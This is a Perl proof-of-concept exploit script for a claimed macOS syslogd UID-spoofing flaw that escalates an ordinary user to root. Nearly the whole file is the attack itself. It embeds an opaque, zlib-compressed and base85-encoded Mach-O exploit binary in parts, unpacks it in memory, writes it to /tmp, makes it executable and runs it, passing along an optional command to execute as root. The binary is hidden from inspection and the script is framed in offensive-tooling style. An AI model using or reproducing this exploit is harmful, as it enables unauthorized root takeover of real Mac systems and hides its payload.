#!/usr/bin/perl
# CVE-2026-113929 — macOS syslogd ASL UID spoofing -> root.
# Perl launcher in the Adaptix dev/safari-mac/launcher style: the Mach-O is
# zlib-compressed + base85 in parts inside this file, unpacked IN MEMORY, then
# written to a temp file under /tmp and exec'd (no mount, no hdiutil, no compiler).
# (Adaptix reference: ~/work/Adaptix/dev/safari-mac/launcher/make_perl_launcher.py)
#
# Usage (run as the normal uid, not root):
#   perl poc.pl                 # default root command (prints id/whoami, writes /tmp/avre-root-proof.txt)
#   perl poc.pl 'id -u; whoami' # custom root command
#
# Exit codes: 0 PWNED, 1 FAIL, 2 usage/environment.
# Tested on macOS 27.2.1 26B131 (xnu-13432.41.4~25, arm64), stock /usr/bin/perl 5.34.1.

use strict;
use warnings;
use Compress::Zlib ();
use File::Temp qw(tempdir);
use POSIX qw(setsid _exit);

my @PARTS = (
    'c-rlq3v?7!n#XTdcSr{U2@oW{mf{U6Aq=2#5bTz)(;34niI5erQt7Tv_oQERS7V~6!N?qXLS_@!8J+c<mGzw6A&8zFhnYps5W~O*ob^G_S(q7D0=_!3a',
    '`1&Fqx61X)os!#!eivjo^j6iJ63()|Gw(heN;8EZ{OdZeX)ZvCJKyYHZW#kEEnXGLvYH5uxzFSF{}&2MlpgQ2!bF8f*=TjAij0H-v80rOvVKGhkt_zIt',
    'Pw$24kC<q{m+khZ7E2Ug7xOlDn6bEkC~u;WDm+<;)PVoQfrt6+`5gOc}V&;Kwi?EX$f&rwt@Cm)D+Ql()t*psnfUTJ=9>q~(ulvFhjr%gfF(%DX#Fi)s',
    '07P@ZK_{jfaQtNO!gWQg*-yu5!;)8a+z=Zb0(U$Eu^^&2(ZDDPciK&K;`npKu#!Fzo{x9kggLPM1I*$AUNd+vZ1FVe5Fta@cnL<y)v*RSY0qrChyZAr@',
    'y#aEff$rE}x#f}Pxym<Mt@`}`W&~Gt!@c2k+3qJ%NB+E4+ZBRXjE-ycAyrtJ`*bw74aju-Sh(c4n3Wu(jc&;9PMUK`7szZJ`tVJ$ZUR|0_uNTZ!HfGR$',
    'xfM+@-{*j?<K@}XwB-`>)R^z3CClzyQe2YiOS@6dp^O2|(zIZD4orgQNg+>%*S6V>a#O6paL7>UFq%x{ebEAXJlHLZ;dvqG<AbeW=eK2ssU6M(@=qKhc',
    'oZKx_=nBev1nwr-&Z}`UGI1E_-lDRN=u7hyX&qw#sB(Bq<rk&&Q;&x`GnM{g+pM*vn5j)&t|~==JV%GI@9=2*y1qSVJ6otypOKuy1f|6zl;azUC#J>j@',
    '6D;j*4>UrvJ5%hE{FLxaAr&%o$&D^uXrrr;<rbd0_KS?lmUGjl-Nx_t;KmI-9T0hbkwQLOX8m%z5M=aah|y#1ACqf^lx{)MC!YBBq5(Am|zlY93c*Me{',
    '&=2ev?b@0`xWJEDH!E*LINMb74*;6*#IEfU8e#u4vo+JiyP=K0h0yg$LZBwm8J;;hr!N@w#z3{Px_fZf=oC$E8^UhuGr3lD;m*otx3)y}4otFA_q<y^4',
    'zXwK&ELo+!y?Z<mx<5=ss$04uVSJIRN_3VdyrOm%=KMR$?-YJcL0d>7a#LzwM{mEo$9R53#7_Z0OHU+Yr(6h|H!)m1Y1kyCC?H$-xdg9|t<2_5`A44&x',
    'Ayd;HypPiO*@RorTV@jEOG^yNULKTeA*h$ITND3bWXL-&!xMutWE;t5^7>%2;uzCYe_Rqj3K?oJ$pPyW>{@875qbk(KSnp>a&<E@ThE^{5>@=|rSU$<H',
    'xu*4k0q`JyBq7&`!qCEVi>rdf}9DD=;JHrSEC+zS=)%i%$e+()7j9sPFs-ktM11BHQMCHekr!dbHJLpc5PR2rYJcZJ1r;YdVq8J_1HBKA)dS@XM)|(>v',
    'TOF^_J{RXR_0{O0Khcg%z&i+|-Zv82P7lUDiytZ%(IfJUJ7J2gZB(ijw#j@jp4^UnJV#G9~e@63BR9NsrzNO&Pb1H%4Ntr!@Y_3wn#+&v1;#u6H&)0D)',
    '&AJW;JDj`hTk6@yxas&T(<jWLE;a_T9VuF0vV_46nC`7`}|Mn8Y4pZoRmSNi#^erD70Eb3>gejcWuZTflmbgW`&^YvNaILeb#e|8m2e=i31zMo7cz4+M',
    'ZeG5H&So9u7Z!UTV(OZmO2YUDz?A?XlTJ(0H7ej9wdXJ*_Q}ni>w-vp1^d3eJ{~u3p9eTe<FNod;=(*ABNAGU%d~Ru0Y=Pu+FOcr_hLnJBfuy>;A<40-',
    'Y{{&$<;yE(Ex&V!AZd{_TML9|D;px}tVk%N%?iWWQ=q{owMZ-|1yo6iN{SQ=MFNUnibdh0QH`pF?~TC)J&Mn-y4h4WbA<v0N;vFS3!?Q=O$`+ILp3#!)',
    'TIQ2Ax-j!LbXyXEL|ws)TrbrEnPSRPBW!t%U3wc%U2hF7sJ>}Y0X0Eu99M@a2<M%^3vsD%@+znSwSrl^6Q~X)o4_yQ6;+sCAn3PFQ`hlV??<cbgK~vUA',
    's>5KxHxBgSVnB1TPSBs|yR~%`05TW~-WOb~NS=sgY=bTW<~-J_oWjrRoONFU^O`oGT0b)CFro>%Kt^)u2)hb%D!90@5rG1TBEWc&SzUf_goeewr0zMu?',
    'Zqa`AWAb^KjAgTGg1@b~KI5mrGFEc)vl-(`0GsvnUx@Y=WN?@!CQ&rVe$6Hkkm_0Ir;AP9mW2!bF8f*`&{<Z&z9SH^_8Tp>3*)7C<N0U!v1AP9mW2!bF',
    '8f*^>$D(d+6(I4h^E4M%8b{n@lxZTBV2e${gJ<RP}+`iB4X>R+uwGL<WMInM92!bF8f*=Tj_<v^fWG17v%eZn~an;H$Z>?MtQzCA*a#4h}*yVuY^2(YL',
    't(Bvy-y^e?Ep}WmYb<oH_ThRa2;=2N*`mQk;qorl!lE_^537+#D1s^%lv<~{^r(Cg(O@{@3u+$J5^BGyhEdGGd@(JGej)hPp^z5UB1%}s^<Z*LPgDdEd',
    'JSt-O^$|DmrwD_;ZQ`wNIOL0YBQf3m6I!6dxm<2p}DHW+AC2%+-hWl8j%CWiYtt&f~bHRaE0qpc|mOm$co<|aw(dgAdJ=4B7QXpiU~5yU}8Y=1=&P7;M',
    'MOorm3=5Rj|RPSy=msw3YSkBYLd({V5C?1vb}a{GDVB*V}9Z>$XN^4Xo?F5sn;T;CByj<yMYhEIvm)$FOHp*I8`Rt4zAqq#rct%_iM!(vO?;QzqSR(z{',
    'K%)1<ph`c;!YV$#P<`ix2A(%*EA>-<N;aTPPxl;iJTWbt+%&5X6#xNaN2?}k6EfGfXo?KrN($F=0+;23*_c@c@pYSg8KRXMEG`$LMG!4M3(aV+8*f1Gb',
    'HK{nt}ll4J${v;b>1`j!whnPZqE~ci*zywK6jq@G?si}~f)5aX-({^AsrzXS&X6K+OBo8r7&U?`Gznu+3M3C6PpAq$Ch!74_N3b!`ijxSZ5iYT<<Y}OL',
    'irXbI^?Rn5LP|M8IOLM+if)!~o@WI7i|fZ3<6gRR(mpNxXj}d>&m|Ij?)WmX^u4d|eDM_fuknw&Iy;2SmI*gZ8MkHYYk>mo-{zIIeda&#(Qi+kbTqs>H',
    'T>*DJD;x%b@h5Wtw*}MYsKZ28Oe>iHr}`S4||%N@tc1B##7tZ&dXdkZTstQzV;7mc1(FpoLKbGdovdw9$r#;<ilhBCAZ}sTD`G4RP^}zCvHFTqc`eqT>',
    '8d=(Y@;qy?^+tTgNwiL2opIAP9mW2!bF8f*=TjAP9mW2!bF8f*=TjAP9mWh`()c|G#YhUE0+Cf6`xQ|G%TcMfU%*n=){nk#;b4>HYtz`1jzwmH~b7{q-',
    ')s|KCCWz588hdZ_*XvImuS;r;(M^4~#tB~4$+{(nx>{(sIZ-2d;U?7{p0p%yREuS4$FXE*h$$^O~<_1R7P_1VASetiw5dNmAPugl)AufeomU&9sd*Vka',
    '$udm@7?$_7J_v;%rpjn!};C_9be80X<(|&!Oe80ZErv3W%^8NbuUEzLx`>uGuzBYZozUN<Tocfzn+b?&&zN!oD*SFWSU*BFM{@i|j`=NaC($BrGLceZ1',
    'vs!5TY`NI>_5GH%ulKRmWTw44*_hEiL9+bL_NGv26YPE48?XB^c`fUkU}Ni_v9gMJR(s$7F!ordmCgGj*!K;8myOx`wtzijVLRT2upSHRJ29Pwv8-RZg',
    'zjx{2-b$O|AaUUb9M`rOt8Oj;tkfii8YkH2H~GV-kw|RFF2;L6`1A()CtpjMRvnM3!7)>;V(j1736`o&&!+0axrW-gf;vrIiF27t_l5{SH=D3AkGfyw>',
    'Pf+67|eih02+5Z?_A!lgG1I1>AQl+;{8O_b-O_xC7e7(e_nn|MpIc{ND#fdtU<X<>|?+5cBpxTGqo_1*xIzQ7HG!JB6)1a2$v5i4cApgq2S-uKVd4q3!',
    'e4tnKMZMjd<J$!!(brm{z{edgL<I1aiJ{Li8M>ZwMaRGRzK(!i_jF$wBl&(lttYP3TtZ8$A$F}7nlYdgWyeEJT9`ayjg8p=EvmlWE5FwMA^#8kt^dD_G',
    '?tgRQyubN`i<rh<o_~VwbJ1X=(9lIk{muHj7@g?9FF#D}PhOuB{4Too1S?iCUX)0@~Z7SQ^)KoSS`Wwb--YD;kB3lM)Ef{AnIwi7sIiq2$3ArCXEV7DY',
    'F=2hD05%}3x1-&})^9qStQf^?O|J;7-Zql8zM92u#k|YTCg;O*D{q8%MjZ_Cyy0MNSw^|Ruaom9z;&?Cur4V-X%V{3<NR}rutOhfVDEr?$g|?uhcOQKy',
    '5-l#xI8|YwVtr#?U)SrdNba$z~)2W_Z_#4+kxQ)5C(nThi!s-I_UKA1J`ZE>%%jrB^SmJ6DJt{urz;onm;PdACu-^mF8cQ=Ko!qKPk<hmge7(<`<;--%',
    '0atPV>KO_$$Gmb3$l6{k@mk3J2FSzYqGI8PC%EGvMcQ|5Na%asM><bGiQ!_=~y!A^0n}{{i@Gx&JQsKj8jx@Ef`RHu&4P|3~nj<Ni_bJGlQl@PE(!!{C',
    '3w{nx?A?E`7&z`y;S12493;8=LIT8!7LSe3SK;6dBK$1C%`fliT$3EDT1AP9mW2!bF8f*=TjAP9mW2!bF8f*=TjAP9mW2!bF8f*=TjAP9mW2!bF8f*=T',
    'jAP9mW2!bF8f*=TjAP9mW2!bF8f*=TjAP9mW2!bF8f*=Tj_$%fyz90QIZg+CKo7?@|9^&>bZWG*o#x3Lf&}Va-&+Qa$3%R{*IHL_e34$O9f*=TjAP9mW',
    '2!bF8f*=TjAP9mW2!bF8f*=TjAP9mW2!bF8f*=TjAPB<5=*dh*YnNp?swu8o+2yU3Yhp^o%~mdouok-<P+VSFQ=+wURP}pgwz9?UuJ^kkd8}Hl_66N)1',
    'j2ZEQMPDsQ69zTXDuvhgYd8#iG(7kazUwes!NZ`2N4a1Bfg;KK`o*7t7;g<49pkPqUaZbU!!U<pBq&XsOnHii)s-iEc-*DS~;d?u|tGjUq~xQ!>Y@t_~',
    'mdYqG6=dC?jl?v4X36d6|`1dnM|JTa9c`BXU5EMwJ>BqpBb(paxvwdQ@Ie8v?T8_lI1HrY8tvwY7*}4T55V%rcl5P<%l)Q4V<ZyNzk8>{S(PuxS?7Gn|',
    'R%`k`m|LF+bw=^>-QZqGD+Ct(cNPMe{xLk)gigQ0JPBL|$S3`1K4)VX?@sOK2=Z0b6TO?s6{*P8T$CcW9Dn@#$0lYYvi+f916Nq3rbmr1{B(nn1Cm`R^',
    '8>G8r~Jq(VKa9jmP2DT*}S-jmx!+|ZC4F@zi%VYY_T(A*vWMV(SF%FKgSC|)(n5;%!N?4V{O1(d%xETz=pc}^`lVyFr!35cWLrvBP)%lZbh#5TOSRP{1',
    '@VS_p7z0xxHQmm82&AS$YEBz-luz4%*_@gX7nqNOrjR_uG&%1<)Bkoh3=vUc13x2@k0%I+sUzB$XvIl{)5r@)B~JrgyuV!%_3pR~>?ubGhg`A}3EVs{)',
    'lYlEPxh=?vi{5u$Gx#T>!E^^-7f!J%bRljgD*cZv;F-ipM7ZO^Od2lUQeg>NOyOwxV$nWxpCLV`!@e!Pm?o#)6c){@vpr#=W4Mif7R=m_xyd;hdIr{1J',
    'e!(@$5h}e)N_OPfy2R`ub1bRC(<$ZhY4I`VR|AqED7Y-<h$~G3nI_l^q8T{-!ARpFjUUt91K}',
);

my $ALPH = '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz!#$%&()*+-;<=>?@^_`{|}~';
my %DEC;
for my $i (0 .. 84) { $DEC{substr($ALPH, $i, 1)} = $i; }

sub b85decode {
    my ($s) = @_;
    my $padding = (5 - (length($s) % 5)) % 5;
    $s .= '~' x $padding;
    my $out = '';
    for (my $i = 0; $i < length($s); $i += 5) {
        my $acc = 0;
        for my $c (split //, substr($s, $i, 5)) {
            $acc = $acc * 85 + $DEC{$c};
        }
        $out .= pack('N', $acc);
    }
    substr($out, -$padding) = '' if $padding;
    return $out;
}

my $blob = join('', @PARTS);
my $compressed = b85decode($blob);
my $binary = Compress::Zlib::uncompress($compressed);
die "unpack failed\n" unless defined $binary;

my $dir = tempdir('.avre-XXXXXX', DIR => '/tmp', CLEANUP => 0);
my $path = "$dir/poc";
open(my $fh, '>', $path) or die "open $path: $!\n";
binmode($fh);
print $fh $binary;
close($fh);
chmod 0700, $path or die "chmod $path: $!\n";

my $pid = fork();
die "fork: $!\n" unless defined $pid;
if ($pid == 0) {
    setsid();
    if (@ARGV) { exec { $path } $path, $ARGV[0]; }
    else        { exec { $path } $path; }
    _exit(1);
}
waitpid($pid, 0);
my $rc = $?;
unlink $path;
rmdir $dir;
my $sig = $rc & 127;
exit($sig ? 128 + $sig : ($rc >> 8));
